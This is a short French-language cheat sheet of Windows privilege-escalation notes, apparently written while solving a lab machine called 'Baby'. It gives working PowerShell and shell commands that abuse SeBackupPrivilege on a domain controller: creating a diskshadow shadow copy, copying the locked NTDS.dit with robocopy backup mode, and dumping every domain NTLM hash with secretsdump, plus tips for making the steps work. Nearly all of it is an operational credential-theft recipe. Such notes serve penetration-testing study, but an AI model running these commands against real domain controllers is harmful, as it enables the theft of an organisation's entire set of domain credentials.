# Privesc Windows

## SeBackupPrivilege — dump NTDS.dit

### Creer une shadow copy avec diskshadow
```powershell
$lines = @("set context persistent nowriters", "set metadata C:\Temp\meta.cab", "add volume C: alias cdrive", "create", "expose %cdrive% Z:")
[System.IO.File]::WriteAllLines("C:\Temp\ds.txt", $lines)
diskshadow /s C:\Temp\ds.txt
```
- Quand l'utiliser : quand on a `SeBackupPrivilege` sur un DC. NTDS.dit est verrouille, il faut une shadow copy pour le copier.
- Option cle : ecrire le script en ASCII (`WriteAllLines`), pas `Out-File` qui ecrit en UTF-16 et corrompt le parsing de diskshadow.
- Lu sur : Baby

### Copier NTDS.dit depuis la shadow copy
```powershell
robocopy /B Z:\Windows\NTDS C:\Temp ntds.dit
```
- Quand l'utiliser : apres avoir expose la shadow copy sur Z:. `/B` active le mode backup (utilise SeBackupPrivilege).
- Lu sur : Baby

### Extraire les hashes du domaine depuis NTDS.dit
```bash
secretsdump -ntds ntds.dit -system system.hive LOCAL
```
- Quand l'utiliser : apres avoir exfiltre ntds.dit et system.hive. Donne tous les hashes NTLM du domaine.
- Lu sur : Baby
